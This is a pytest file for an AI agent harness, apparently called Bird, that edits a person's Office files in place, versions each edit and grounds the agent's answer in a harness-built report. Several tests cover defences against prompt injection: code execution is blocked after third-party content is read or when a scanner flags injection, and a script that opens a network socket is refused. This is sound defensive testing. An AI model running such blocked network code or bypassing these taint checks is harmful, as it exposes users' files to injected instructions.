"""Work package « documents » (11/12/2026): the person's real Word / PowerPoint / Excel file is edited in place by
the agent (birds/harness/officetools.py: typed operations by id, or a script run on Bird's computer), each edit is a
new version with a report the harness builds by opening the result again, the answer is grounded in that report,
the person's own attachment does not raise the « instructions » confirmation for code, more file types are read
(tools/morefiles.py), make_slides takes a look and an exact count, the workbook planner writes A1 and hands over to
the agent when its typed plan cannot do the request, and a compound canvas edit never drops a step silently.

A scripted model plays Bird 35B; the Bird Runner is played by a local Python process in a temporary folder."""

from __future__ import annotations

import hashlib
import io
import json
import subprocess
import sys
import zipfile

import pytest

from birds.canvas import intent, officemap
from birds.harness import agentfirst, guard, officetools
from birds.harness import runner as runner_mod
from birds.harness.agent import Agent, Hooks, _read_untrusted
from birds.harness.config import Config, Context
from birds.harness.tools import files as files_tool
from birds.harness.tools import morefiles
from birds.harness.workbook import formula as F
from birds.harness.workbook import hooks as wb_hooks
from birds.harness.workbook import planner as P
from birds.harness.workbook.model import map_text, open_book
from birds.harness.workbook.ops import State

# ---------------------------------------------------------------- fixtures: real files


def docx_bytes() -> bytes:
    from docx import Document

    d = Document()
    d.add_heading("Rapport Acme 2026", 0)
    d.add_paragraph("Acme progresse de 12 % cette année.")
    t = d.add_table(rows=3, cols=2)
    t.style = "Table Grid"
    t.cell(0, 0).text, t.cell(0, 1).text = "Ville", "Ventes"
    t.cell(1, 0).text, t.cell(1, 1).text = "Lyon", "120"
    d.sections[0].header.paragraphs[0].text = "Acme — confidentiel"
    out = io.BytesIO()
    d.save(out)
    return out.getvalue()


def pptx_bytes() -> bytes:
    from pptx import Presentation
    from pptx.util import Inches

    prs = Presentation()
    for title in ("Plan stratégique", "Marché", "Budget"):
        s = prs.slides.add_slide(prs.slide_layouts[1])
        s.shapes.title.text = title
        s.placeholders[1].text = "Point A\nPoint B"
    s = prs.slides[2]
    tb = s.shapes.add_table(2, 2, Inches(1), Inches(4), Inches(6), Inches(1)).table
    tb.cell(0, 0).text, tb.cell(0, 1).text, tb.cell(1, 0).text, tb.cell(1, 1).text = "Poste", "k€", "Plants", "40"
    s.notes_slide.notes_text_frame.text = "Insister sur le budget"
    out = io.BytesIO()
    prs.save(out)
    return out.getvalue()


def xlsx_bytes() -> bytes:
    from openpyxl import Workbook

    wb = Workbook()
    ws = wb.active
    ws.title = "Ventes"
    ws.append(["Mois", "Ventes", "Coûts"])
    for i, m in enumerate(("Janvier", "Février", "Mars", "Avril"), 1):
        ws.append([m, 1000 * i, 600 * i])
    out = io.BytesIO()
    wb.save(out)
    return out.getvalue()


def call(tool: str, **args) -> str:
    params = "".join(f"<parameter={k}>\n{v if isinstance(v, str) else json.dumps(v, ensure_ascii=False)}\n</parameter>\n"
                     for k, v in args.items())  # fmt: skip
    return f"<tool_call>\n<function={tool}>\n{params}</function>\n</tool_call>"


class Scripted:
    def __init__(self, texts):
        self.texts, self.prompts = list(texts), []

    def generate(self, prompt, max_tokens, stop=None, **kw):
        self.prompts.append(prompt)
        text = self.texts.pop(0) if self.texts else "Fini."
        return {"text": text, "completion_tokens": 20, "prompt_tokens": 100, "finish_reason": "stop"}


class Tok:
    def apply_chat_template(self, msgs, tools=None, add_generation_prompt=True, tokenize=False, **kw):
        return json.dumps({"tools": [t["function"]["name"] for t in tools or []],
                           "messages": [{"role": m["role"], "content": m.get("content")} for m in msgs]},
                          ensure_ascii=False)  # fmt: skip


@pytest.fixture(autouse=True)
def _env(monkeypatch):
    for k in ("BIRD_AGENT_FIRST", "BIRD_AGENT_DEFER", "BIRD_WORKBOOK_HANDOVER", "BIRD_WORKBOOK_PLAN_S"):
        monkeypatch.delenv(k, raising=False)


def agent_for(texts, tmp_path, **cfg_kw):
    cfg = Config(workspace=tmp_path, audit_file=None, agent_first=True, **cfg_kw)
    llm = Scripted(texts)
    return Agent(llm, Tok(), cfg, confirm=lambda tool, args: True, search=object(), hooks=Hooks()), llm


def offered(llm, i=0) -> list[str]:
    return json.loads(llm.prompts[i])["tools"]


def ctx_for(tmp_path, **kw) -> Context:
    ctx = Context(config=Config(workspace=tmp_path, audit_file=None, **kw), http=None, lang="fr")
    ctx.agent_first = True
    return ctx


class RunStub:
    lang, flagged = "fr", False


# ---------------------------------------------------------------- versions of a file


def test_a_family_of_versions_and_which_one_a_name_means(tmp_path):
    (tmp_path / "rapport.docx").write_bytes(docx_bytes())
    (tmp_path / "bird_out").mkdir()
    (tmp_path / "bird_out" / "rapport-v2.docx").write_bytes(docx_bytes())
    assert officetools.family("rapport-v3.docx") == ("rapport", ".docx", 3)
    assert officetools.family("rapport.docx") == ("rapport", ".docx", 1)
    got = officetools.versions(tmp_path, "rapport.docx")
    assert sorted(got) == [1, 2]
    # the person's own name means the newest version; a name with a version means that one
    assert officetools.resolve(tmp_path, "rapport.docx")[1] == 2
    assert officetools.resolve(tmp_path, "rapport-v1.docx")[1] == 1
    assert officetools.resolve(tmp_path, "rapport-v7.docx") is None
    assert officetools.resolve(tmp_path, "autre.docx") is None and officetools.resolve(tmp_path, "notes.txt") is None
    assert officetools.families(tmp_path) == [{"name": "rapport.docx", "latest": "rapport-v2.docx", "versions": [1, 2]}]


# ---------------------------------------------------------------- the tools are offered with an office file only


def test_the_office_tools_are_offered_only_when_the_conversation_holds_an_office_file(tmp_path):
    agent, llm = agent_for(["Bonjour."], tmp_path)
    agent.run("bonjour")
    assert "edit_office_file" not in offered(llm) and "run_office_script" not in offered(llm)
    (tmp_path / "rapport.docx").write_bytes(docx_bytes())
    agent, llm = agent_for(["Bonjour."], tmp_path)
    agent.run("bonjour")
    assert "edit_office_file" in offered(llm) and "run_office_script" not in offered(llm)  # no runner here
    agent, llm = agent_for(["Bonjour."], tmp_path, runner_url="http://runner.test", runner_token="t")
    agent.run("bonjour")
    assert {"edit_office_file", "run_office_script"} <= set(offered(llm))
    # the context note names the file and says how it is changed (a fact; the model decides)
    assert "rapport.docx" in llm.prompts[0] and "edit_office_file" in json.loads(llm.prompts[0])["messages"][-1]["content"]


def test_the_schemas_are_strict_and_name_every_operation():
    one, two = officetools.schemas(True)
    assert one["function"]["name"] == "edit_office_file" and two["function"]["name"] == "run_office_script"
    assert one["function"]["parameters"]["additionalProperties"] is False
    for tool in (one, two):
        parameters = tool["function"]["parameters"]
        assert "base_revision" in parameters["properties"]
        assert "base_revision" not in parameters["required"]  # existing clients can still write
    for op in officemap.OPS:
        assert op in one["function"]["description"], op
    assert [s["function"]["name"] for s in officetools.schemas(False)] == ["edit_office_file"]
    assert set(officetools.NAMES) <= set(agentfirst.META)


# ---------------------------------------------------------------- read_file: the structural map


def map_revision(ctx, name):
    text = files_tool.read_file({"path": name}, ctx)
    return next(s.removeprefix("base_revision=") for s in text.splitlines() if s.startswith("base_revision="))


@pytest.mark.parametrize("renumber", [False, True])
def test_office_revision_rejects_stale_map_and_preserves_manual_changes_after_reread(tmp_path, renumber):
    from docx import Document

    original = tmp_path / "rapport-v2.docx"
    original.write_bytes(docx_bytes())
    name = "rapport.docx"
    rev = map_revision(ctx_for(tmp_path), name)
    assert rev == "v2-" + hashlib.sha256(original.read_bytes()).hexdigest()
    # A browser save can reuse a filename, and each MCP call gets a fresh context.
    latest = tmp_path / "rapport-v3.docx" if renumber else original
    doc = Document(original)
    doc.paragraphs[0].text = "Titre validé par la cliente"
    doc.save(latest)
    manual = latest.read_bytes()
    ctx = ctx_for(tmp_path)
    args = {"path": name, "base_revision": rev,
            "operations": [{"op": "replace_text", "find": "12 %", "replace": "15 %"}]}
    with pytest.raises(guard.ToolError, match="base_revision"):
        officetools.edit(None, args, RunStub(), ctx)
    assert not ctx.files and not ctx.widgets and not (tmp_path / "bird_out").exists()
    args["base_revision"] = map_revision(ctx_for(tmp_path), name)
    officetools.edit(None, args, RunStub(), ctx)
    assert ctx.files == ["bird_out/rapport-v4.docx" if renumber else "bird_out/rapport-v3.docx"]
    saved = Document(tmp_path / ctx.files[0])
    assert saved.paragraphs[0].text == "Titre validé par la cliente"
    assert "15 %" in saved.paragraphs[1].text
    assert latest.read_bytes() == manual


def test_office_revision_rejects_an_identical_copy_with_a_new_version(tmp_path):
    name = "budget.xlsx"
    data = xlsx_bytes()
    (tmp_path / name).write_bytes(data)
    ctx = ctx_for(tmp_path)
    rev = map_revision(ctx, name)
    (tmp_path / "budget-v2.xlsx").write_bytes(data)
    args = {"path": name, "operations": [{"op": "set_text", "id": "Ventes!A2", "text": "Avril"}]}
    for invalid in [rev, "", None]:
        with pytest.raises(guard.ToolError, match="base_revision"):
            officetools.edit(None, dict(args, base_revision=invalid), RunStub(), ctx)
    assert not ctx.files


def test_read_file_gives_the_agent_the_map_with_ids_and_the_plain_text_to_others(tmp_path):
    (tmp_path / "plan.pptx").write_bytes(pptx_bytes())
    ctx = ctx_for(tmp_path)
    text = files_tool.read_file({"path": "plan.pptx"}, ctx)
    assert "[s3] slide Title and Content" in text and "table" in text and "[s3.notes] notes: Insister sur le budget" in text
    assert "edit_office_file" in text and "never rebuild" in text
    assert ctx.read_own is True  # the person's own attachment
    ctx.agent_first = False  # the 4B's trained path: the plain reader, byte for byte as before
    plain = files_tool.read_file({"path": "plan.pptx"}, ctx)
    assert "[s3]" not in plain and "Budget" in plain


def test_a_big_file_is_read_by_pages(tmp_path):
    from docx import Document

    d = Document()
    for i in range(900):
        d.add_paragraph(f"Paragraphe numéro {i}")
    d.save(tmp_path / "long.docx")
    o = officemap.outline((tmp_path / "long.docx").read_bytes(), "long.docx")
    assert o["next"] and o["next"] <= officemap.MAX_LINES and o["lines"] == 900
    ctx = ctx_for(tmp_path)
    first = files_tool.read_file({"path": "long.docx"}, ctx)
    assert "[p1] " in first and "start" in first and "[p899]" not in first
    ctx.read_start = o["next"]
    second = files_tool.read_file({"path": "long.docx"}, ctx)
    assert "[p1] " not in second and f"[p{o['next'] + 1}]" in second
    assert ctx.read_start == 0  # one page per call


def test_take_extra_keeps_the_agents_own_arguments_out_of_the_trained_schemas(tmp_path):
    ctx = ctx_for(tmp_path)
    args = agentfirst.take_extra("read_file", {"path": "a.docx", "start": 400}, ctx)
    assert args == {"path": "a.docx"} and ctx.read_start == 400
    args = agentfirst.take_extra("make_slides", {"title": "T", "slides": [], "theme": "night", "accent": "#1D4ED8",
                                                 "total": 8}, ctx)  # fmt: skip
    assert args == {"title": "T", "slides": []}
    assert ctx.deck_options == {"theme": "night", "accent": "1D4ED8", "total": 8}
    agentfirst.take_extra("make_slides", {"title": "T", "slides": [], "theme": "rainbow", "total": 900}, ctx)
    assert ctx.deck_options == {}  # outside the schema: dropped, never guessed


# ---------------------------------------------------------------- typed operations on the real file


def test_an_edit_makes_a_new_version_of_the_real_file_with_a_verified_report(tmp_path):
    from docx import Document

    original = docx_bytes()
    (tmp_path / "rapport.docx").write_bytes(original)
    ctx = ctx_for(tmp_path)
    text = officetools.edit(None, {"path": "rapport.docx", "operations": [
        {"op": "replace_text", "find": "Acme", "replace": "Orion"},
        {"op": "set_text", "id": "t1.r3.c1", "text": "Paris"},
        {"op": "set_text", "id": "t1.r3.c2", "text": "95"},
        {"op": "insert_after", "id": "t1", "text": "Conclusion : une bonne année."},
        {"op": "set_text", "id": "p99", "text": "x"},
    ]}, RunStub(), ctx)  # fmt: skip
    assert (tmp_path / "rapport.docx").read_bytes() == original  # the original stays
    assert ctx.files == ["bird_out/rapport-v2.docx"]
    d = Document(tmp_path / "bird_out" / "rapport-v2.docx")
    body = "\n".join(p.text for p in d.paragraphs)
    assert "Orion" in body and "Acme" not in body and "Conclusion : une bonne année." in body
    assert d.tables[0].cell(2, 0).text == "Paris" and d.tables[0].style.name == "Table Grid"
    assert "Orion" in d.sections[0].header.paragraphs[0].text
    # what the model reads: the harness's report, the refusal named, the rule
    assert "rapport-v2.docx" in text and "REFUSED" in text and "p99" in text and "Preserved" in text
    rep = ctx.office_reports[0]["report"]
    assert rep["applied"] and rep["refused"] and rep["counts"]["changed"] >= 3
    assert any(p["what"] == "tables" and p["kept"] for p in rep["preserved"])
    card = ctx.widgets[0]
    assert card["type"] == "officeedit" and card["version"] == 2 and card["versions"] == [1, 2] and card["refused"]
    assert {c["what"] for c in card["changes"]} <= {"changed", "added", "removed", "note", "more"}
    assert len(json.dumps(card, ensure_ascii=False).encode()) < 8000
    # a second edit starts from the newest version and makes the third
    officetools.edit(None, {"path": "rapport.docx", "operations": [{"op": "set_text", "id": "p2", "text": "Nouveau."}]},
                     RunStub(), ctx)  # fmt: skip
    d3 = Document(tmp_path / "bird_out" / "rapport-v3.docx")
    assert d3.paragraphs[1].text == "Nouveau." and "Orion" in d3.paragraphs[0].text


def test_refused_operations_change_nothing_and_say_why(tmp_path):
    (tmp_path / "plan.pptx").write_bytes(pptx_bytes())
    ctx = ctx_for(tmp_path)
    with pytest.raises(guard.ToolError) as e:
        officetools.edit(None, {"path": "plan.pptx", "operations": [{"op": "set_text", "id": "s9.1", "text": "x"}]},
                         RunStub(), ctx)  # fmt: skip
    assert "every operation was refused" in str(e.value) and "s9.1" in str(e.value)
    assert ctx.files == [] and not ctx.widgets and ctx.office_reports[0]["delivered"] is False
    with pytest.raises(guard.ToolError) as e:
        officetools.edit(None, {"path": "plan.pptx", "operations": [{"op": "explode"}]}, RunStub(), ctx)
    assert "unknown op" in str(e.value)
    with pytest.raises(guard.ToolError) as e:
        officetools.edit(None, {"path": "absent.pptx", "operations": []}, RunStub(), ctx)
    assert "plan.pptx" in str(e.value)  # the files that exist are named


def test_a_deck_keeps_its_table_notes_and_layouts_and_an_earlier_version_is_restored(tmp_path):
    from pptx import Presentation

    original = pptx_bytes()
    (tmp_path / "plan.pptx").write_bytes(original)
    ctx = ctx_for(tmp_path)
    o = officemap.outline(original, "plan.pptx")
    title = next(i["id"] for i in o["items"] if i["text"] == "Budget")
    table = next(i["id"] for i in o["items"] if i["type"] == "table")
    officetools.edit(None, {"path": "plan.pptx", "operations": [
        {"op": "set_text", "id": title, "text": "Budget 2027"},
        {"op": "add_slide", "id": "s3", "title": "Risques", "bullets": ["Gel tardif", "Prix de l'eau"]},
        {"op": "add_rows", "id": table, "rows": [["Irrigation", "25"], ["Filets", "12"], ["Main-d'œuvre", "60"]]},
        {"op": "delete", "id": "s1"},
    ]}, RunStub(), ctx)  # fmt: skip
    prs = Presentation(tmp_path / "bird_out" / "plan-v2.pptx")
    titles = [s.shapes.title.text for s in prs.slides]
    assert titles == ["Marché", "Budget 2027", "Risques"]
    tb = next(sh for sh in prs.slides[1].shapes if sh.has_table).table
    assert len(tb.rows) == 5 and tb.cell(4, 0).text == "Main-d'œuvre"
    assert prs.slides[1].notes_slide.notes_text_frame.text == "Insister sur le budget"
    assert prs.slides[2].slide_layout.name == "Title and Content"  # the file's own layout, not a Bird one
    # restore: no operation on the first version makes it the newest again, byte for byte
    text = officetools.edit(None, {"path": "plan-v1.pptx", "operations": []}, RunStub(), ctx)
    assert "plan-v3.pptx" in text
    assert (tmp_path / "bird_out" / "plan-v3.pptx").read_bytes() == original
    assert ctx.widgets[-1]["how"] == "restore" and ctx.widgets[-1]["from"] == 1 and ctx.widgets[-1]["version"] == 3
    with pytest.raises(guard.ToolError):
        officetools.edit(None, {"path": "plan.pptx", "operations": []}, RunStub(), ctx)  # nothing to do on the newest


def test_a_workbook_gets_a1_formulas_filled_down_a_total_row_and_a_chart(tmp_path):
    from openpyxl import load_workbook

    (tmp_path / "ventes.xlsx").write_bytes(xlsx_bytes())
    ctx = ctx_for(tmp_path)
    text = officetools.edit(None, {"path": "ventes.xlsx", "operations": [
        {"op": "set_value", "id": "Ventes!D1", "value": "Marge"},
        {"op": "set_value", "id": "Ventes!D2:D5", "value": "=B2-C2"},
        {"op": "add_rows", "id": "Ventes!", "rows": [["Total", "=SUM(B2:B5)", "=SUM(C2:C5)", "=SUM(D2:D5)"]]},
        {"op": "add_chart", "id": "Ventes!F2", "chart": "bar", "values": "Ventes!B1:B5", "categories": "Ventes!A2:A5",
         "title": "Ventes par mois"},
        {"op": "set_value", "id": "RC!A1", "value": 1},
    ]}, RunStub(), ctx)  # fmt: skip
    ws = load_workbook(tmp_path / "bird_out" / "ventes-v2.xlsx")["Ventes"]
    assert [ws[f"D{r}"].value for r in range(1, 6)] == ["Marge", "=B2-C2", "=B3-C3", "=B4-C4", "=B5-C5"]
    assert ws["A6"].value == "Total" and ws["D6"].value == "=SUM(D2:D5)" and len(ws._charts) == 1
    assert "REFUSED" in text and "RC" in text and "Ventes" in text  # the sheets that exist are named
    assert ctx.office_reports[0]["report"]["facts"]["charts"] == 1


def test_a_theme_change_shows_in_the_report_and_a_rebuild_is_refused_in_the_same_turn(tmp_path):
    """Live 11/12/2026: « set_theme accent1 » was applied but the report showed nothing; the model, reading no
    theme change, called make_slides and delivered a second deck in Bird's template."""
    (tmp_path / "plan.pptx").write_bytes(pptx_bytes())
    ctx = ctx_for(tmp_path)
    text = officetools.edit(None, {"path": "plan.pptx", "operations": [
        {"op": "set_theme", "colors": {"accent1": "1F6FEB"}, "background": "0B1F3A"},
        {"op": "add_slide", "id": "s3", "title": "Risques", "bullets": ["Gel", "Eau"]}]}, RunStub(), ctx)  # fmt: skip
    rep = ctx.office_reports[0]["report"]
    theme = next(c for c in rep["changes"] if c["type"] == "theme")
    assert "accent1=1F6FEB" in theme["after"] and "background=0B1F3A" in theme["after"]
    lines = officetools.change_lines(rep, "fr", 10)
    assert lines[0].startswith("thème : couleur d'accent 1 #") and "→ #1F6FEB" in lines[0] and "fond" in lines[0]
    assert "diapo 4 — ajout : « disposition « Title and Content » »" in lines
    assert not any("notes" in x for x in lines)  # the new slide's empty notes page is not a change
    assert officetools.change_lines(rep, "en", 10)[0].startswith("theme: accent colour 1 #")
    assert "accent" in text and not officetools.preserved_text(rep, "fr", kept=False)  # asked, so not « lost »
    # the same turn may not rebuild the deck with Bird's own template…
    with pytest.raises(guard.ToolError) as e:
        files_tool.make_slides({"title": "Plan", "slides": [{"title": "A", "bullets": ["b"]}]}, ctx)
    assert "plan.pptx" in str(e.value) and "set_theme" in str(e.value)
    # …a document is another kind of file, and a turn that edited nothing makes what it wants
    officetools.no_rebuild(ctx, "make_document")
    fresh = ctx_for(tmp_path)
    # (a sound deck: since 11/12/2026 the agent's thin deck is sent back first, tools/deckcheck.py)
    sound = [{"title": f"Axe {i}", "bullets": ["Un fait utile et daté", "Un second fait chiffré"]} for i in range(6)]
    assert files_tool.make_slides({"title": "Plan", "subtitle": "Les bons réflexes pour toute l'équipe", "slides": sound}, fresh)
    ctx.agent_first = False
    officetools.no_rebuild(ctx, "make_slides")  # only the agent loop's rule


def test_long_texts_are_shown_at_the_place_that_changed_and_refusals_in_french():
    b = "Le marché européen a porté l'activité d'Acme, en particulier en Allemagne et en Espagne où deux contrats ont été signés."
    before, after = officetools._window(b, b.replace("Acme", "Orion"))
    assert before == "… européen a porté l'activité d'Acme, en particulier en Allemagne …"
    assert after == "… européen a porté l'activité d'Orion, en particulier en Allemagne …"
    assert officetools._window("court", "plus court") == ("court", "plus court")
    twice = "En 2026, Acme a augmenté son chiffre d'affaires de 12 % grâce à deux sites. Les équipes d'Acme comptent 340 personnes."
    before, after = officetools._window(twice, twice.replace("Acme", "Orion"))
    assert before.startswith("En 2026, Acme") and before.endswith("…") and len(before) < 70 and "Orion" in after
    rep = {"refused": ["refused set_text on p99: no such item in this file",
                       "refused set_value on RC!A1: no sheet « RC » in this file (sheets: Ventes, Synthèse)",
                       "refused replace_text « Acme »: this text is not in the file",
                       "refused add_chart at X: something new"]}  # fmt: skip
    assert officetools.refused_lines(rep, "fr") == [
        "p99 : cet élément n'existe pas dans le fichier",
        "RC!A1 : la feuille « RC » n'existe pas (feuilles : Ventes, Synthèse)",
        "« Acme » : ce texte n'est pas dans le fichier", "add_chart at X — something new"]  # fmt: skip
    assert officetools.refused_lines(rep, "en")[0] == "set_text on p99 — no such item in this file"


# ---------------------------------------------------------------- « everything as code » on Bird's computer


@pytest.fixture
def local_runner(monkeypatch, tmp_path_factory):
    """The Bird Runner played by this machine: a folder per session, the code run by this Python."""
    root = tmp_path_factory.mktemp("runner")
    ran = []

    def put_file(cfg, session, name, data, client=None):
        (root / name).write_bytes(data)
        return {"name": name, "bytes": len(data)}

    def get_file(cfg, session, name, client=None):
        try:
            return (root / name).read_bytes()
        except OSError:
            raise runner_mod.RunnerError("no such file") from None

    def execute(cfg, code, *, kind="python", timeout=10.0, session="", client=None, on_output=None, join=""):
        ran.append(code)
        r = subprocess.run([sys.executable, "-I", "-c", code], cwd=root, capture_output=True, text=True, timeout=60)
        return {"exit_code": r.returncode, "stdout": r.stdout, "stderr": r.stderr, "timed_out": False}

    monkeypatch.setattr(runner_mod, "put_file", put_file)
    monkeypatch.setattr(runner_mod, "get_file", get_file)
    monkeypatch.setattr(runner_mod, "execute", execute)
    monkeypatch.setattr(runner_mod, "session_of", lambda cfg, ctx=None: "s1")
    return ran


RUNNER = {"runner_url": "http://runner.test", "runner_token": "t"}
SCRIPT = (
    "from pptx import Presentation\n"
    "prs = Presentation('in.pptx')\n"
    "for s in prs.slides:\n"
    "    s.shapes.title.text = s.shapes.title.text.upper()\n"
    "prs.save('out.pptx')\n"
    "print('3 titres')\n"
)


@pytest.mark.parametrize("legacy", [False, True])
def test_script_checks_revision_before_runner_and_again_before_delivery(tmp_path, local_runner, monkeypatch, legacy):
    from pptx import Presentation

    src = tmp_path / "plan.pptx"
    src.write_bytes(pptx_bytes())
    ctx = ctx_for(tmp_path, **RUNNER)
    args = {"path": src.name, "code": SCRIPT, "base_revision": map_revision(ctx, src.name)}
    deck = Presentation(src)
    deck.slides[0].shapes.title.text = "Titre manuel"
    deck.save(src)
    with pytest.raises(guard.ToolError, match="base_revision"):
        officetools.script(None, args, RunStub(), ctx)
    assert not local_runner and not ctx.files
    args["base_revision"] = map_revision(ctx, src.name)
    if legacy:
        del args["base_revision"]
    get_file = runner_mod.get_file

    def save_concurrently(*a, **kw):
        deck.slides[0].shapes.title.text = "Titre final"
        deck.save(src)
        return get_file(*a, **kw)

    with monkeypatch.context() as m:
        m.setattr(runner_mod, "get_file", save_concurrently)
        with pytest.raises(guard.ToolError, match="base_revision"):
            officetools.script(None, args, RunStub(), ctx)
    assert local_runner and not ctx.files and not list((tmp_path / "bird_out").iterdir())
    args["base_revision"] = map_revision(ctx, src.name)
    officetools.script(None, args, RunStub(), ctx)
    assert Presentation(src).slides[0].shapes.title.text == "Titre final"
    assert Presentation(tmp_path / ctx.files[0]).slides[0].shapes.title.text == "TITRE FINAL"


def test_a_script_runs_on_the_real_file_and_its_result_is_checked_and_kept(tmp_path, local_runner):
    from pptx import Presentation

    (tmp_path / "plan.pptx").write_bytes(pptx_bytes())
    ctx = ctx_for(tmp_path, **RUNNER)
    text = officetools.script(None, {"path": "plan.pptx", "code": SCRIPT}, RunStub(), ctx)
    prs = Presentation(tmp_path / "bird_out" / "plan-v2.pptx")
    assert [s.shapes.title.text for s in prs.slides] == ["PLAN STRATÉGIQUE", "MARCHÉ", "BUDGET"]
    assert "plan-v2.pptx" in text and "The script printed" in text and "3 titres" in text
    # the script stays with the file, as a file of the conversation
    assert ctx.files == ["bird_out/plan-v2.pptx", "bird_out/plan-v2.script.txt"]
    assert (tmp_path / "bird_out" / "plan-v2.script.txt").read_text("utf-8") == SCRIPT
    card = ctx.widgets[0]
    assert card["how"] == "script" and card["script"] == "plan-v2.script.txt" and card["counts"]["changed"] == 3
    assert ctx.office_reports[0]["report"]["facts"]["tables"] == 1  # preserved, counted by the harness


def test_a_failing_script_comes_back_with_its_error_and_a_stale_result_is_never_taken(tmp_path, local_runner):
    (tmp_path / "plan.pptx").write_bytes(pptx_bytes())
    ctx = ctx_for(tmp_path, **RUNNER)
    officetools.script(None, {"path": "plan.pptx", "code": SCRIPT}, RunStub(), ctx)  # leaves an out.pptx behind
    with pytest.raises(guard.ToolError) as e:
        officetools.script(None, {"path": "plan.pptx", "code": "raise ValueError('boum en ligne 1')\n"}, RunStub(), ctx)
    assert "boum en ligne 1" in str(e.value) and "call run_office_script again" in str(e.value)
    with pytest.raises(guard.ToolError) as e:  # runs, saves nothing: the earlier run's out.pptx is not this one's
        officetools.script(None, {"path": "plan.pptx", "code": "print('rien de sauvé ici')\n"}, RunStub(), ctx)
    assert "out.pptx" in str(e.value)
    with pytest.raises(guard.ToolError) as e:  # refused before it runs
        officetools.script(None, {"path": "plan.pptx", "code": "import socket\nsocket.create_connection(('a', 1))\n"},
                           RunStub(), ctx)  # fmt: skip
    assert "may not run" in str(e.value)
    assert [f for f in ctx.files if f.endswith(".pptx")] == ["bird_out/plan-v2.pptx"]


def test_no_script_without_a_runner_nor_after_third_party_content(tmp_path, local_runner):
    (tmp_path / "plan.pptx").write_bytes(pptx_bytes())
    with pytest.raises(guard.ToolError) as e:
        officetools.script(None, {"path": "plan.pptx", "code": SCRIPT}, RunStub(), ctx_for(tmp_path))
    assert "edit_office_file" in str(e.value)
    ctx = ctx_for(tmp_path, **RUNNER)
    ctx.fetched.append(["web", "a page"])  # something that is not the person's file was read
    with pytest.raises(guard.ToolError) as e:
        officetools.script(None, {"path": "plan.pptx", "code": SCRIPT}, RunStub(), ctx)
    assert "outside the conversation" in str(e.value) and not local_runner
    ctx = ctx_for(tmp_path, **RUNNER)
    ctx.fetched.append(["file", "the person's deck"])
    ctx.own_reads = 1
    flagged = RunStub()
    flagged.flagged = True  # the injection scanner found something, even in the person's own file
    with pytest.raises(guard.ToolError):
        officetools.script(None, {"path": "plan.pptx", "code": SCRIPT}, flagged, ctx)
    assert officetools.script(None, {"path": "plan.pptx", "code": SCRIPT}, RunStub(), ctx)  # their own file: runs


# ---------------------------------------------------------------- the person's own attachment and the confirmation


def test_the_persons_own_attachment_does_not_taint_code_but_third_party_content_does(tmp_path):
    ctx = ctx_for(tmp_path)
    assert _read_untrusted(ctx, "run_python") is False  # nothing read
    ctx.fetched.append(["file", "ventes"])
    ctx.own_reads = 1
    assert _read_untrusted(ctx, "run_python") is False and _read_untrusted(ctx, "run_command") is False
    assert _read_untrusted(ctx, "draft_email") is True  # every other gated tool keeps the rule
    assert _read_untrusted(ctx) is True
    ctx.fetched.append(["web", "a page"])  # one third-party read: the run is tainted for code too
    assert _read_untrusted(ctx, "run_python") is True


def test_read_file_says_which_files_are_the_persons_own(tmp_path):
    (tmp_path / "notes.txt").write_text("bonjour", "utf-8")
    (tmp_path / "pieces-jointes").mkdir()
    (tmp_path / "pieces-jointes" / "a.txt").write_text("x", "utf-8")
    (tmp_path / "canvas").mkdir()
    (tmp_path / "canvas" / "page.txt").write_text("written by Bird, maybe from the web", "utf-8")
    ctx = ctx_for(tmp_path)
    files_tool.read_file({"path": "notes.txt"}, ctx)
    assert ctx.read_own is True
    files_tool.read_file({"path": "pieces-jointes/a.txt"}, ctx)
    assert ctx.read_own is True
    files_tool.read_file({"path": "canvas/page.txt"}, ctx)
    assert ctx.read_own is False


def test_in_the_loop_an_own_file_read_lets_code_run_without_the_confirmation(tmp_path, monkeypatch):
    from birds.harness.agent import TOOLS

    (tmp_path / "ventes.csv").write_text("mois,ventes\njanvier,10\n", "utf-8")
    asked = []
    monkeypatch.setitem(TOOLS, "run_python", lambda args, ctx: "42")

    def run_with(read_name):
        cfg = Config(workspace=tmp_path, audit_file=None, agent_first=True, allow_python=True)
        llm = Scripted([call("read_file", path=read_name), call("run_python", code="print(6*7)"), "C'est 42."])
        agent = Agent(llm, Tok(), cfg, confirm=lambda tool, args: (asked.append(tool), True)[1], search=object(),
                      hooks=Hooks())  # fmt: skip
        return agent.run("calcule la somme de ventes.csv")

    run = run_with("ventes.csv")
    assert [s.tool for s in run.steps if not s.error] == ["read_file", "run_python"] and asked == []
    (tmp_path / "canvas").mkdir()
    (tmp_path / "canvas" / "page.html").write_text("<p>texte du web</p>", "utf-8")
    run_with("canvas/page.html")
    # not the person's attachment, nothing detected in it: code on the runner still runs without asking (owner
    # 11/12/2026, « Bird demande toujours l'avis sans raison » ; agent._gate_tainted); a detected injection asks
    assert asked == []


# ---------------------------------------------------------------- the answer is built from the harness's report


def _edited_ctx(tmp_path):
    (tmp_path / "rapport.docx").write_bytes(docx_bytes())
    ctx = ctx_for(tmp_path)
    officetools.edit(None, {"path": "rapport.docx", "operations": [
        {"op": "replace_text", "find": "Acme", "replace": "Orion"}, {"op": "set_text", "id": "p99", "text": "x"}]},
        RunStub(), ctx)  # fmt: skip
    return ctx


def test_the_answer_states_the_report_and_drops_the_claims_it_does_not_support(tmp_path, monkeypatch):
    ctx = _edited_ctx(tmp_path)
    answer = ("J'ai remplacé Acme par Orion partout. J'ai aussi rempli la deuxième ligne du tableau. "
              "Voulez-vous que j'ajoute une conclusion ?")  # fmt: skip
    seen = {}

    def unsupported(agent, content, said, deadline=None):
        seen["said"], seen["sentences"] = said, officetools.sentences(content)
        return [2]

    monkeypatch.setattr(officetools, "unsupported", unsupported)
    out, info = officetools.grounded_answer(object(), answer, ctx, "fr")
    assert out.startswith("**rapport-v2.docx** — version 2, vérifiée par Bird en rouvrant le fichier")
    assert "« Rapport Acme 2026 » → « Rapport Orion 2026 »" in out
    assert "Non fait :" in out and "p99 : cet élément n'existe pas dans le fichier" in out and "Conservé :" in out
    assert "rempli la deuxième ligne" not in out  # the unsupported sentence is gone
    assert "J'ai remplacé Acme par Orion partout." in out and "Voulez-vous que j'ajoute une conclusion ?" in out
    assert info == {"checked": True, "kept": 2, "removed": 1}
    assert len(seen["sentences"]) == 3 and "p99" in seen["said"]
    # no verdict (no model, a timeout): the harness's statement alone, never the unchecked text
    monkeypatch.setattr(officetools, "unsupported", lambda *a, **k: None)
    out, info = officetools.grounded_answer(object(), answer, ctx, "fr")
    assert "J'ai aussi rempli" not in out and "Orion" in out and info["checked"] is False and info["removed"] == 3
